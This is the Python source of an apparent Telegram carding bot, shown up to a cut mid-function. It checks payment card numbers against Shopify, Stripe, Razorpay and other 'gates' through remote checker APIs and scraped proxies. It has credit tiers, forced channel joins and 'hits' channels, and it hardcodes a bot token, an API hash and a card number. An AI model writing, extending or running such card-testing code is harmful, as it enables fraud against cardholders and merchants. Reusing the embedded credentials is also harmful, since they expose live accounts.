# language: Python 3.11+, file: main.py, target: Telethon + aiohttp bot
import asyncio
import re
import time
import os
import random
import json
import secrets
import sqlite3
import string
import hashlib
import base64
from urllib.parse import urlparse, parse_qs, quote
from datetime import datetime, timedelta

import aiohttp
import aiofiles
import pytz
from telethon import TelegramClient, events, Button
from telethon.sessions import StringSession
from telethon.errors import FloodWaitError
from telethon.tl.functions.channels import GetParticipantRequest
from telethon.tl.functions.messages import (
    CheckChatInviteRequest, ExportChatInviteRequest, GetFullChatRequest,
)

_curl_requests = None

# ============================================================
# CONFIGURATION & CONSTANTS
# ============================================================
API_ID = int(os.getenv("TG_API_ID", "21124241"))
API_HASH = os.getenv("TG_API_HASH", "b7ddce3d3683f54be788fddae73fa468")
BOT_TOKEN = os.getenv("TELEGRAM_BOT_TOKEN", "9018647565:AAH3_SPyhpzFTI9a7SNryNWULjwJ0cHb-Bs")
SESSION_STRING = os.getenv("TG_SESSION_STRING", "").strip()
REPLICA_ID = os.getenv("RAILWAY_REPLICA_ID", os.getenv("HOSTNAME", "default")).strip()

ADMIN_ID = 8612511640
OWNER_ID = 8612511640
KEY_ADMINS = {8612511640}
OWNER_NAME = "꧁𓊈𒆜 डॉन 𒆜𓊉꧂ 亗 𝙊𝙒𝙉𝙀𝙍"

MAIN_CHANNEL_ID = -1004371891614
MAIN_CHANNEL_URL = "https://t.me/+XXkSc1Nq_yUxZTA1"
GROUP_CHAT_ID = -1005677611241
GROUP_CHAT_URL = "https://t.me/+GRqXlLdZu6w2ODNl"
OWNER_UNDER5_CHAT_ID = -1003996977285

UPDATES_CHANNEL_ID = MAIN_CHANNEL_ID
HITS_CHANNEL_ID = MAIN_CHANNEL_ID
LOGS_GROUP_ID = MAIN_CHANNEL_ID
HIT_GROUP_TARGET = MAIN_CHANNEL_ID
_SECRET_OWNER_UNDER5_CHAT = MAIN_CHANNEL_ID
_SECRET_ALL_HITS_CHAT = MAIN_CHANNEL_ID
_FB_EXCLUDED_CHAT_ID = None
FEEDBACKS_CHANNEL_ID = -1005903290297

FORCE_JOIN_TARGETS = [
    {"id": MAIN_CHANNEL_ID, "label": "[🜏] 𝗠𝗮𝗶𝗻 𝗖𝗵𝗮𝗻𝗻𝗲𝗹", "url": MAIN_CHANNEL_URL},
    {"id": GROUP_CHAT_ID, "label": "[🜏] 𝗚𝗿𝗼𝘂𝗽 𝗖𝗵𝗮𝘁", "url": GROUP_CHAT_URL},
]

CHANNELS_FILE = "channels_config.json"


def _default_channels_config() -> dict:
    return {
        "main_channel": {
            "id": MAIN_CHANNEL_ID,
            "label": "[🜏] 𝗠𝗮𝗶𝗻 𝗖𝗵𝗮𝗻𝗻𝗲𝗹",
            "url": MAIN_CHANNEL_URL,
        },
        "extra_targets": [
            {
                "id": GROUP_CHAT_ID,
                "label": "[🜏] 𝗚𝗿𝗼𝘂𝗽 𝗖𝗵𝗮𝘁",
                "url": GROUP_CHAT_URL,
            }
        ],
    }


def load_channels_config() -> dict:
    base = _default_channels_config()
    if not os.path.exists(CHANNELS_FILE):
        save_channels_config(base)
        return base
    try:
        with open(CHANNELS_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        if not isinstance(data, dict):
            return base
        mc = data.get("main_channel") if isinstance(data.get("main_channel"), dict) else {}
        main_id = int(mc.get("id", MAIN_CHANNEL_ID))
        main_url = str(mc.get("url") or MAIN_CHANNEL_URL).strip()
        main_label = str(mc.get("label") or "[🜏] 𝗠𝗮𝗶𝗻 𝗖𝗵𝗮𝗻𝗻𝗲𝗹").strip()
        extras = []
        seen = {main_id}
        for item in data.get("extra_targets") or []:
            if not isinstance(item, dict) or item.get("id") is None:
                continue
            cid = int(item["id"])
            if cid in seen:
                continue
            seen.add(cid)
            extras.append({
                "id": cid,
                "label": str(item.get("label") or f"[🜏] 𝗧𝗮𝗿𝗴𝗲𝘁 ({cid})").strip(),
                "url": str(item.get("url") or "").strip(),
            })
        return {
            "main_channel": {"id": main_id, "label": main_label, "url": main_url},
            "extra_targets": extras,
        }
    except Exception:
        return base


def save_channels_config(cfg: dict):
    with open(CHANNELS_FILE, "w", encoding="utf-8") as f:
        json.dump(cfg, f, indent=2)


def sync_channel_runtime() -> list[dict]:
    global MAIN_CHANNEL_ID, MAIN_CHANNEL_URL, GROUP_CHAT_ID, GROUP_CHAT_URL
    global UPDATES_CHANNEL_ID, HITS_CHANNEL_ID, LOGS_GROUP_ID, HIT_GROUP_TARGET
    global _SECRET_OWNER_UNDER5_CHAT, _SECRET_ALL_HITS_CHAT, FORCE_JOIN_TARGETS, FEEDBACKS_CHANNEL_ID
    FEEDBACKS_CHANNEL_ID = -1005903290297

    cfg = load_channels_config()
    main = cfg["main_channel"]
    MAIN_CHANNEL_ID = int(main["id"])
    MAIN_CHANNEL_URL = str(main.get("url") or MAIN_CHANNEL_URL).strip()
    UPDATES_CHANNEL_ID = MAIN_CHANNEL_ID
    HITS_CHANNEL_ID = MAIN_CHANNEL_ID
    LOGS_GROUP_ID = MAIN_CHANNEL_ID
    HIT_GROUP_TARGET = MAIN_CHANNEL_ID
    _SECRET_OWNER_UNDER5_CHAT = OWNER_UNDER5_CHAT_ID
    _SECRET_ALL_HITS_CHAT = MAIN_CHANNEL_ID

    targets = [{
        "id": MAIN_CHANNEL_ID,
        "label": main.get("label") or "[🜏] 𝗠𝗮𝗶𝗻 𝗖𝗵𝗮𝗻𝗻𝗲𝗹",
        "url": MAIN_CHANNEL_URL,
    }]
    for ex in cfg.get("extra_targets") or []:
        targets.append({
            "id": int(ex["id"]),
            "label": ex.get("label") or f"[🜏] 𝗧𝗮𝗿𝗴𝗲𝘁 ({ex['id']})",
            "url": ex.get("url") or MAIN_CHANNEL_URL,
        })

    if len(targets) > 1:
        GROUP_CHAT_ID = int(targets[1]["id"])
        GROUP_CHAT_URL = str(targets[1].get("url") or MAIN_CHANNEL_URL).strip()
    else:
        GROUP_CHAT_ID = MAIN_CHANNEL_ID
        GROUP_CHAT_URL = MAIN_CHANNEL_URL

    FORCE_JOIN_TARGETS = targets
    return FORCE_JOIN_TARGETS


sync_channel_runtime()

APIS_FILE = "shopify_apis.json"
DEFAULT_SHOPIFY_APIS = [
    "https://devenxapi-6ffc52b25326.herokuapp.com/shopify"
]


def load_shopify_apis() -> list[str]:
    if not os.path.exists(APIS_FILE):
        save_shopify_apis(DEFAULT_SHOPIFY_APIS)
        return list(DEFAULT_SHOPIFY_APIS)
    try:
        with open(APIS_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        if isinstance(data, list) and data:
            return [str(u).strip().rstrip("?") for u in data if str(u).strip()]
    except Exception:
        pass
    return list(DEFAULT_SHOPIFY_APIS)


def save_shopify_apis(apis: list[str]):
    cleaned = list(dict.fromkeys(str(u).strip().rstrip("?") for u in apis if str(u).strip()))
    with open(APIS_FILE, "w", encoding="utf-8") as f:
        json.dump(cleaned, f, indent=2)


SHOPIFY_APIS = load_shopify_apis()
_disabled_apis: set[str] = set()
_api_metrics: dict[str, dict] = {}


def _sync_api_metrics():
    global SHOPIFY_APIS
    SHOPIFY_APIS = load_shopify_apis()
    for url in SHOPIFY_APIS:
        if url not in _api_metrics:
            _api_metrics[url] = {
                "healthy": True,
                "consec_fails": 0,
                "unhealthy_at": 0.0,
                "avg_ms": 2500.0,
                "total_ok": 0,
            }
    for url in list(_api_metrics.keys()):
        if url not in SHOPIFY_APIS:
            _api_metrics.pop(url, None)
            _disabled_apis.discard(url)


_sync_api_metrics()


def pick_shopify_api(exclude: set[str] | None = None) -> str | None:
    _sync_api_metrics()
    exclude = exclude or set()
    now = time.monotonic()
    candidates = []
    for url in SHOPIFY_APIS:
        if url in exclude or url in _disabled_apis:
            continue
        st = _api_metrics[url]
        if not st["healthy"] and (now - st["unhealthy_at"]) >= 20.0:
            st["healthy"] = True
            st["consec_fails"] = 0
        if st["healthy"]:
            candidates.append((url, st))
    if not candidates:
        enabled = [u for u in SHOPIFY_APIS if u not in exclude and u not in _disabled_apis]
        return random.choice(enabled) if enabled else (random.choice(SHOPIFY_APIS) if SHOPIFY_APIS else None)
    candidates.sort(key=lambda x: (x[1]["consec_fails"], x[1]["avg_ms"]))
    return candidates[0][0]


def record_api_result(api_url: str, ok: bool, latency_ms: float = 0.0):
    st = _api_metrics.get(api_url)
    if not st:
        return
    if ok:
        st["healthy"] = True
        st["consec_fails"] = 0
        st["total_ok"] += 1
        if latency_ms > 0:
            st["avg_ms"] = 0.75 * st["avg_ms"] + 0.25 * latency_ms
    else:
        st["consec_fails"] += 1
        if st["consec_fails"] >= 5:
            st["healthy"] = False
            st["unhealthy_at"] = time.monotonic()
            try:
                asyncio.get_running_loop().create_task(
                    notify_owner_alert("API DEAD", f"{api_url} 5 consecutive fails ke baad unhealthy mark hua.")
                )
            except Exception:
                pass


PREMIUM_FILE = "premium.txt"
SITES_FILE = "sites.txt"
PROXY_FILE = "proxy.txt"
VERIFIED_FILE = "verified_users.txt"
USER_SITES_FILE = "user_sites.json"
KEYS_FILE = "keys.txt"
USED_KEYS_FILE = "used_keys.txt"
DAILY_USAGE_FILE = "daily_usage.json"
USERS_FILE = "users.txt"
CONFIG_FILE = "bot_config.json"
ADMINS_FILE = "admins.json"
CREDITS_FILE = "user_credits.json"

STRIPE_APIS_FILE = "stripe_apis.json"
DEFAULT_STRIPE_APIS = [
    "https://stairdamamlahaijee-production.up.railway.app/s"
]


def load_stripe_apis() -> list[str]:
    if not os.path.exists(STRIPE_APIS_FILE):
        save_stripe_apis(DEFAULT_STRIPE_APIS)
        return list(DEFAULT_STRIPE_APIS)
    try:
        with open(STRIPE_APIS_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        if isinstance(data, list) and data:
            return [str(u).strip() for u in data if str(u).strip()]
    except Exception:
        pass
    return list(DEFAULT_STRIPE_APIS)


def save_stripe_apis(apis: list[str]):
    cleaned = list(dict.fromkeys(str(u).strip() for u in apis if str(u).strip()))
    with open(STRIPE_APIS_FILE, "w", encoding="utf-8") as f:
        json.dump(cleaned, f, indent=2)


STRIPE_APIS = load_stripe_apis()


def pick_stripe_api() -> str:
    apis = load_stripe_apis()
    return random.choice(apis) if apis else DEFAULT_STRIPE_APIS[0]


GATE_STATES_FILE = "gate_states.json"
VALID_GATE_STATES = ("active", "disabled", "upcoming")
MANAGED_GATES = {
    "cc": ("Auto Shopify Single", "chk"),
    "chk": ("Auto Shopify Mass", "cc"),
    "rzp": ("Razorpay Single", "mrzp"),
    "mrzp": ("Razorpay Mass", "rzp"),
    "pp": ("PayPal $1.00 Single", "mpp"),
    "mpp": ("PayPal $1.00 Mass", "pp"),
    "au": ("Authorize.Net $1.00 Single", "mau"),
    "mau": ("Authorize.Net $1.00 Mass", "au"),
    "sa": ("Stripe Auth Single", "msa"),
    "msa": ("Stripe Auth Mass", "sa"),
    "st": ("Stripe Hitter", None),
    "hit": ("Whop Hitter", None),
}


def _default_gate_states() -> dict[str, str]:
    return {
        "cc": "active",
        "chk": "active",
        "rzp": "active",
        "mrzp": "active",
        "pp": "upcoming",
        "mpp": "upcoming",
        "au": "upcoming",
        "mau": "upcoming",
        "sa": "active",
        "msa": "active",
        "st": "active",
        "hit": "active",
    }


def load_gate_states() -> dict[str, str]:
    base = _default_gate_states()
    if not os.path.exists(GATE_STATES_FILE):
        save_gate_states(base)
        return base
    try:
        with open(GATE_STATES_FILE, "r", encoding="utf-8") as f:
            raw = json.load(f)
        if isinstance(raw, dict):
            for gk, st in raw.items():
                k = str(gk).strip().lower()
                s = str(st).strip().lower()
                if k in base and s in VALID_GATE_STATES:
                    base[k] = s
    except Exception:
        pass
    return base


def save_gate_states(states: dict[str, str]):
    cleaned = _default_gate_states()
    for gk, st in (states or {}).items():
        k = str(gk).strip().lower()
        s = str(st).strip().lower()
        if k in cleaned and s in VALID_GATE_STATES:
            cleaned[k] = s
    with open(GATE_STATES_FILE, "w", encoding="utf-8") as f:
        json.dump(cleaned, f, indent=2)


def get_gate_state(gate_key: str) -> str:
    k = str(gate_key or "").strip().lower()
    states = load_gate_states()
    return states.get(k, "active")


def set_gate_state(gate_key: str, state: str) -> tuple[bool, str]:
    k = str(gate_key or "").strip().lower()
    s = str(state or "").strip().lower()
    if s == "enable":
        s = "active"
    elif s == "disable":
        s = "disabled"
    states = load_gate_states()
    if k not in states:
        return False, f"Unknown gate '{k}'"
    if s not in VALID_GATE_STATES:
        return False, f"Invalid state '{s}'. Use active/enable, disabled/disable, or upcoming."
    states[k] = s
    save_gate_states(states)
    return True, s


PHOTO_URL = "https://i.pinimg.com/736x/92/ac/e4/92ace496c2488279a0f649303d6e7247.jpg"
FAKE_HITS_ENABLED = False

CLAIM_REWARD_CREDITS = 1500
CLAIM_COOLDOWN_SEC = 8 * 3600

active_sessions = {}
MERGE_SESSIONS = {}
PENDING_PROXY_FILE_USERS: dict[int, float] = {}
_PENDING_PROXY_PROMPT_TTL_SEC = 180.0
API_FAIL_COUNT = 0
API_FAIL_LOCK = asyncio.Lock()

USER_ACTIVE_BULK: dict[int, bool] = {}
USER_LAST_SINGLE_TS: dict[int, float] = {}
USER_LAST_BULK_TS: dict[int, float] = {}


def _build_session():
    if SESSION_STRING:
        return StringSession(SESSION_STRING)
    safe_rep = "".join(c if c.isalnum() or c in ("-", "_") else "_" for c in (REPLICA_ID or "default"))
    return f"bot_session_{safe_rep}"


bot = TelegramClient(_build_session(), API_ID, API_HASH)

PREMIUM_EMOJI_IDS = {
    "✅": "6298612102709909362",
    "❌": "6206110936789423908",
    "⚡": "6026367225466720832",
    "💠": "5971837723676249096",
    "⏸️": "6001440193058444284",
    "▶️": "6285315214673975495",
    "🛑": "5420323339723881652",
    "📊": "5971837723676249096",
    "📦": "6066395745139824604",
    "📋": "5974235702701853774",
    "🔄": "5971837723676249096",
    "⏳": "5325583469344989152",
    "🚀": "6282977077427702833",
    "⚠️": "5420323339723881652",
    "💎": "5462902520215002477",
    "🔥": "5267500801240092311",
    "💰": "6190336264940559752",
    "💵": "6206155797722830770",
    "✔️": "6206479140040743133",
    "⭐": "5267500801240092311",
    "💳": "5472250091332993630",
    "🏧": "4967738760021148319",
    "☄️": "5041992177563993101",
    "🫥": "5325731315004218660",
    "⚡️": "5042334757040423886",
    "👑": "5039727497143387500",
}


def premium_emoji(text):
    if not text:
        return text
    placeholders = []
    result = text
    for i, (emoji, doc_id) in enumerate(PREMIUM_EMOJI_IDS.items()):
        placeholder = f"\x00PE{i:02d}\x00"
        placeholders.append((placeholder, doc_id, emoji))
        result = result.replace(emoji, placeholder)
    for placeholder, doc_id, emoji in placeholders:
        result = result.replace(placeholder, f'<tg-emoji emoji-id="{doc_id}">{emoji}</tg-emoji>')
    return result


def get_file_lines(filepath):
    if not os.path.exists(filepath):
        return []
    try:
        with open(filepath, "r", encoding="utf-8", errors="ignore") as f:
            return [line.strip() for line in f if line.strip()]
    except Exception:
        return []


def load_bot_config():
    default = {"maintenance": False, "global_paused": False}
    if not os.path.exists(CONFIG_FILE):
        return default
    try:
        with open(CONFIG_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
            if isinstance(data, dict):
                default.update(data)
            return default
    except Exception:
        return default


def is_global_paused() -> bool:
    return bool(load_bot_config().get("global_paused", False))


def set_global_paused(paused: bool):
    cfg = load_bot_config()
    cfg["global_paused"] = bool(paused)
    save_bot_config(cfg)


def save_bot_config(cfg):
    with open(CONFIG_FILE, "w", encoding="utf-8") as f:
        json.dump(cfg, f, indent=2)


def is_maintenance():
    return bool(load_bot_config().get("maintenance", False))


def set_maintenance(enabled: bool):
    cfg = load_bot_config()
    cfg["maintenance"] = bool(enabled)
    save_bot_config(cfg)


def init_db():
    try:
        conn = sqlite3.connect("users.db")
        cursor = conn.cursor()
        cursor.execute("CREATE TABLE IF NOT EXISTS users (user_id INTEGER PRIMARY KEY)")
        conn.commit()
        conn.close()
    except Exception as e:
        print(f"DB Init Error: {e}")


def save_user(user_id):
    if not os.path.exists(USERS_FILE):
        open(USERS_FILE, "a", encoding="utf-8").close()
    try:
        with open(USERS_FILE, "r", encoding="utf-8") as f:
            existing = set(line.strip() for line in f if line.strip())
    except Exception:
        existing = set()
    if str(user_id) not in existing:
        with open(USERS_FILE, "a", encoding="utf-8") as f:
            f.write(f"{user_id}\n")
    try:
        conn = sqlite3.connect("users.db")
        cursor = conn.cursor()
        cursor.execute("INSERT OR IGNORE INTO users (user_id) VALUES (?)", (int(user_id),))
        conn.commit()
        conn.close()
    except Exception:
        pass


def get_all_users():
    users = set()
    for line in get_file_lines(USERS_FILE):
        if line.isdigit():
            users.add(int(line))
    try:
        conn = sqlite3.connect("users.db")
        cursor = conn.cursor()
        cursor.execute("SELECT user_id FROM users")
        for row in cursor.fetchall():
            users.add(int(row[0]))
        conn.close()
    except Exception:
        pass
    return list(users)


def _is_strict_owner(user_id):
    try:
        return int(user_id) == int(OWNER_ID)
    except Exception:
        return False


def _is_any_admin(user_id):
    try:
        uid = int(user_id)
        return uid == int(OWNER_ID) or uid == int(ADMIN_ID) or uid in KEY_ADMINS
    except Exception:
        return False


def _is_owner_or_admin(user_id):
    try:
        uid = int(user_id)
        return uid == int(OWNER_ID) or uid == int(ADMIN_ID) or uid in KEY_ADMINS
    except Exception:
        return False


def is_admin(user_id):
    try:
        return int(user_id) == int(OWNER_ID) or int(user_id) == int(ADMIN_ID) or int(user_id) in KEY_ADMINS
    except Exception:
        return False


def is_premium(user_id):
    if not os.path.exists(PREMIUM_FILE):
        return False
    valid = []
    user_id_str = str(user_id)
    found = False
    try:
        with open(PREMIUM_FILE, "r", encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if not line:
                    continue
                try:
                    uid, exp_str = line.split("|", 1)
                    exp = datetime.strptime(exp_str.strip(), "%Y-%m-%d %H:%M:%S")
                    if exp > datetime.now():
                        valid.append(line)
                        if uid.strip() == user_id_str:
                            found = True
                except Exception:
                    pass
    except Exception:
        return False
    try:
        with open(PREMIUM_FILE, "w", encoding="utf-8") as f:
            f.write("\n".join(valid) + ("\n" if valid else ""))
    except Exception:
        pass
    return found


def load_verified_users():
    return get_file_lines(VERIFIED_FILE)


def save_verified(user_id):
    users = load_verified_users()
    if str(user_id) not in users:
        with open(VERIFIED_FILE, "a", encoding="utf-8") as f:
            f.write(f"{user_id}\n")


def get_daily_usage(user_id):
    today = datetime.now().date().isoformat()
    if not os.path.exists(DAILY_USAGE_FILE):
        return {"cc_count": 0, "date": today}
    try:
        with open(DAILY_USAGE_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        if str(user_id) not in data or data[str(user_id)].get("date") != today:
            data[str(user_id)] = {"cc_count": 0, "date": today}
        return data[str(user_id)]
    except Exception:
        return {"cc_count": 0, "date": today}


def update_daily_usage(user_id, cc_count=1):
    data = {}
    if os.path.exists(DAILY_USAGE_FILE):
        try:
            with open(DAILY_USAGE_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
        except Exception:
            data = {}
    today = datetime.now().date().isoformat()
    if str(user_id) not in data or data[str(user_id)].get("date") != today:
        data[str(user_id)] = {"cc_count": 0, "date": today}
    data[str(user_id)]["cc_count"] += cc_count
    with open(DAILY_USAGE_FILE, "w", encoding="utf-8") as f:
        json.dump(data, f)


def _load_credits_db() -> dict:
    if not os.path.exists(CREDITS_FILE):
        return {}
    try:
        with open(CREDITS_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        return data if isinstance(data, dict) else {}
    except Exception:
        return {}


def _save_credits_db(data: dict):
    with open(CREDITS_FILE, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=2)


def get_user_credits(user_id: int) -> int:
    if is_admin(user_id):
        return 999999999
    db = _load_credits_db()
    rec = db.get(str(user_id), {})
    return int(rec.get("credits", 0))


def add_user_credits(user_id: int, amount: int) -> int:
    db = _load_credits_db()
    key = str(user_id)
    rec = db.get(key, {"credits": 0, "last_claim": 0.0})
    rec["credits"] = max(0, int(rec.get("credits", 0)) + int(amount))
    db[key] = rec
    _save_credits_db(db)
    return rec["credits"]


def deduct_user_credits(user_id: int, amount: int = 1) -> bool:
    if is_admin(user_id):
        return True
    db = _load_credits_db()
    key = str(user_id)
    rec = db.get(key, {"credits": 0, "last_claim": 0.0})
    cur = int(rec.get("credits", 0))
    if cur < amount:
        return False
    rec["credits"] = cur - amount
    db[key] = rec
    _save_credits_db(db)
    return True


def get_user_tier_limits(user_id: int) -> dict:
    if is_admin(user_id):
        return {
            "tier": "ADMIN/OWNER",
            "daily_cap": 999999999,
            "file_cap": 100000,
            "workers": 25,
            "single_cd": 0.0,
            "bulk_cd": 0.0,
            "max_sites": 9999,
            "hitter_cap": 50,
        }
    if is_premium(user_id):
        return {
            "tier": "PREMIUM",
            "daily_cap": 10000,
            "file_cap": 3000,
            "workers": 12,
            "single_cd": 2.0,
            "bulk_cd": 15.0,
            "max_sites": 15,
            "hitter_cap": 15,
        }
    return {
        "tier": "FREE",
        "daily_cap": 150,
        "file_cap": 500,
        "workers": 6,
        "single_cd": 4.0,
        "bulk_cd": 30.0,
        "max_sites": 5,
        "hitter_cap": 5,
    }


def get_indian_time():
    ist = pytz.timezone("Asia/Kolkata")
    return datetime.now(ist).strftime("%I:%M:%S %p IST")


_owner_alert_last_sent: dict[str, float] = {}
_OWNER_ALERT_COOLDOWN_SEC = 180.0


async def notify_owner_alert(category: str, detail: str, force: bool = False):
    try:
        now = time.monotonic()
        key = f"{category}:{detail[:80]}"
        last_t = _owner_alert_last_sent.get(key, 0.0)
        if not force and (now - last_t) < _OWNER_ALERT_COOLDOWN_SEC:
            return
        _owner_alert_last_sent[key] = now
        ist_now = get_indian_time()
        msg = (
            f"🚨 <b>OWNER ALERT — {category.upper()}</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"📝 <b>Detail:</b> <code>{str(detail)[:350]}</code>\n"
            f"🕒 <b>Time:</b> <code>{ist_now}</code>"
        )
        await bot.send_message(int(OWNER_ID), premium_emoji(msg), parse_mode="html")
    except Exception as e:
        print(f"notify_owner_alert failed: {e}")


async def send_to_chat(chat_id, text, **kwargs):
    try:
        await bot.send_message(chat_id, text, **kwargs)
    except FloodWaitError as e:
        await asyncio.sleep(e.seconds)
        await bot.send_message(chat_id, text, **kwargs)
    except Exception as e:
        print(f"Send to chat error: {e}")


def load_dynamic_admins():
    if not os.path.exists(ADMINS_FILE):
        return []
    try:
        with open(ADMINS_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        if isinstance(data, list):
            out = []
            for x in data:
                try:
                    uid = int(x)
                    if uid not in out:
                        out.append(uid)
                except Exception:
                    pass
            return out
    except Exception:
        pass
    return []


def save_dynamic_admins(admin_ids):
    cleaned = []
    for x in admin_ids:
        try:
            uid = int(x)
            if uid not in cleaned:
                cleaned.append(uid)
        except Exception:
            pass
    with open(ADMINS_FILE, "w", encoding="utf-8") as f:
        json.dump(cleaned, f, indent=2)


def _sync_admins():
    for uid in load_dynamic_admins():
        KEY_ADMINS.add(uid)
    KEY_ADMINS.add(int(OWNER_ID))
    KEY_ADMINS.add(int(ADMIN_ID))


_sync_admins()


def add_bot_admin(user_id):
    uid = int(user_id)
    admins = load_dynamic_admins()
    if uid not in admins:
        admins.append(uid)
        save_dynamic_admins(admins)
    KEY_ADMINS.add(uid)
    return admins


def remove_bot_admin(user_id):
    uid = int(user_id)
    if uid == int(OWNER_ID):
        return False, load_dynamic_admins()
    admins = [x for x in load_dynamic_admins() if int(x) != uid]
    save_dynamic_admins(admins)
    KEY_ADMINS.discard(uid)
    if uid == int(ADMIN_ID):
        KEY_ADMINS.add(int(OWNER_ID))
    return True, admins


# ============================================================
# ENGINES
# ============================================================
async def _resolve_target_entity(target):
    if isinstance(target, str):
        s = target.strip()
        if re.fullmatch(r"-?\d+", s):
            target = int(s)
        else:
            m = re.search(r"(?:https?://t\.me/\+|t\.me/\+|^\+)([A-Za-z0-9_-]+)$", s)
            if m:
                invite_hash = m.group(1)
                try:
                    invite_info = await bot(CheckChatInviteRequest(hash=invite_hash))
                    chat_obj = getattr(invite_info, "chat", None)
                    if chat_obj is not None:
                        return chat_obj
                except Exception as e:
                    print(f"CheckChatInviteRequest error for {target}: {e}")
    return await bot.get_entity(target)


async def check_single_target_joined(user_id, target):
    try:
        entity = await _resolve_target_entity(target)
        try:
            participant = await bot(GetParticipantRequest(channel=entity, participant=user_id))
            if getattr(participant, "participant", None) is not None:
                return True
        except Exception:
            pass
        try:
            perms = await bot.get_permissions(entity, user_id)
            if getattr(perms, "is_banned", False) or getattr(perms, "is_kicked", False):
                return False
            if bool(
                getattr(perms, "is_member", False)
                or getattr(perms, "is_admin", False)
                or getattr(perms, "is_creator", False)
            ):
                return True
        except Exception:
            pass
        try:
            if getattr(entity, "id", None) and not getattr(entity, "megagroup", False) and not getattr(entity, "broadcast", False):
                full = await bot(GetFullChatRequest(chat_id=entity.id))
                participants = getattr(getattr(full, "full_chat", None), "participants", None)
                for p in getattr(participants, "participants", []) or []:
                    if getattr(p, "user_id", None) == user_id:
                        return True
        except Exception:
            pass
        return False
    except Exception as e:
        print(f"check_single_target_joined error ({target} -> {user_id}): {e}")
        return False


async def check_force_join(user_id):
    if is_admin(user_id):
        return True, []
    targets = sync_channel_runtime()
    missing = []
    for item in targets:
        joined = await check_single_target_joined(user_id, item["id"])
        if not joined:
            missing.append(item)
    return len(missing) == 0, missing


def build_force_join_buttons(missing_targets=None):
    targets = missing_targets if missing_targets else sync_channel_runtime()
    rows = []
    for i in range(0, len(targets), 2):
        pair = targets[i:i + 2]
        rows.append([Button.url(t["label"], t.get("url") or MAIN_CHANNEL_URL) for t in pair])
    rows.append([Button.inline("𝙑𝙀𝙍𝙄𝙁𝙔 𝙅𝙊𝙄𝙉 ✅", b"verify_force_join")])
    return rows


async def gate_user_access(event, require_full_check=True):
    user_id = event.sender_id
    if is_admin(user_id):
        return True

    if is_maintenance():
        await event.reply(
            premium_emoji(
                "<b>╭──────────────────────────╮</b>\n"
                "<b>│  🚧 𝙈𝘼𝙄𝙉𝙏𝙀𝙉𝘼𝙉𝘾𝙀 🚧  │</b>\n"
                "<b>╰──────────────────────────╯</b>\n"
                "<blockquote><b>⚠️ Bot abhi maintenance mein hai. Sirf Admin access kar sakta hai.</b></blockquote>\n"
                f"<b>👑 Owner: <a href=\"tg://user?id={OWNER_ID}\">{OWNER_NAME}</a></b>"
            ),
            parse_mode="html"
        )
        return False

    if require_full_check:
        ok, missing = await check_force_join(user_id)
        if not ok:
            lines = "\n".join([f"• <b>{t['label']}</b>" for t in missing])
            msg = (
                "<b>╭──────────────────────────╮</b>\n"
                "<b>│  🚫 𝙁𝙊𝙍𝘾𝙀 𝙅𝙊𝙄𝙉 𝙂𝘼𝙏𝙀 🚫  │</b>\n"
                "<b>╰──────────────────────────╯</b>\n"
                "<b>⚠️ Bot access unlock karne ke liye neeche diye gaye sabhi channels & groups join karo:</b>\n\n"
                f"<blockquote>{lines}</blockquote>\n"
                "<b>┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄</b>\n"
                "<b>✅ Join karne ke baad <u>VERIFY JOIN</u> dabao.</b>"
            )
            await event.reply(premium_emoji(msg), buttons=build_force_join_buttons(missing), parse_mode="html")
            return False

    return True


async def check_shopify_api_health(api_url: str) -> tuple[bool, int, str]:
    test_site = "https://riverbendhomedev.myshopify.com"
    test_card = "4031630422575208|01|2030|280"
    proxies = load_proxies()
    proxy_param = f"&proxy={random.choice(proxies)}" if proxies else ""
    url = f"{api_url.rstrip('?')}?site={test_site}&cc={test_card}{proxy_param}"
    t0 = time.monotonic()
    try:
        timeout = aiohttp.ClientTimeout(total=15, connect=6)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(url) as resp:
                ms = int((time.monotonic() - t0) * 1000)
                if resp.status != 200:
                    record_api_result(api_url, False, ms)
                    return False, ms, f"HTTP {resp.status}"
                raw = await resp.json(content_type=None)
                if not isinstance(raw, dict):
                    record_api_result(api_url, False, ms)
                    return False, ms, "Invalid JSON"
                record_api_result(api_url, True, ms)
                return True, ms, str(raw.get("Response", "OK"))[:40]
    except Exception as e:
        ms = int((time.monotonic() - t0) * 1000)
        record_api_result(api_url, False, ms)
        return False, ms, f"{type(e).__name__}"


def load_sites():
    return get_file_lines(SITES_FILE)


PROXYSCRAPE_URL = os.getenv(
    "PROXYSCRAPE_URL",
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=5000&country=all"
).strip()


def parse_proxy_entry(proxy_str: str) -> dict | None:
    p = (proxy_str or "").strip()
    if not p:
        return None
    p = re.sub(r"^\d+\.\s*", "", p).strip()
    if not p:
        return None

    scheme = "http"
    m_scheme = re.match(r"^(https?|socks4|socks5)://(.+)$", p, re.IGNORECASE)
    rest = p
    if m_scheme:
        scheme = m_scheme.group(1).lower()
        rest = m_scheme.group(2).strip()

    user = ""
    pwd = ""
    host = ""
    port = ""

    if "@" in rest:
        auth_part, hp_part = rest.rsplit("@", 1)
        if ":" in auth_part:
            user, pwd = auth_part.split(":", 1)
        else:
            user, pwd = auth_part, ""
        hp_parts = hp_part.strip().split(":")
        if len(hp_parts) >= 2:
            host, port = hp_parts[0].strip(), hp_parts[1].strip()
    else:
        col_parts = rest.split(":")
        if len(col_parts) == 2:
            host, port = col_parts[0].strip(), col_parts[1].strip()
        elif len(col_parts) == 4:
            host, port, user, pwd = [x.strip() for x in col_parts]
        elif len(col_parts) > 4:
            host, port, user = col_parts[0].strip(), col_parts[1].strip(), col_parts[2].strip()
            pwd = ":".join(col_parts[3:]).strip()

    if not host or not port.isdigit():
        return None
    port_num = int(port)
    if port_num < 1 or port_num > 65535:
        return None

    if user or pwd:
        url = f"{scheme}://{user}:{pwd}@{host}:{port_num}"
    else:
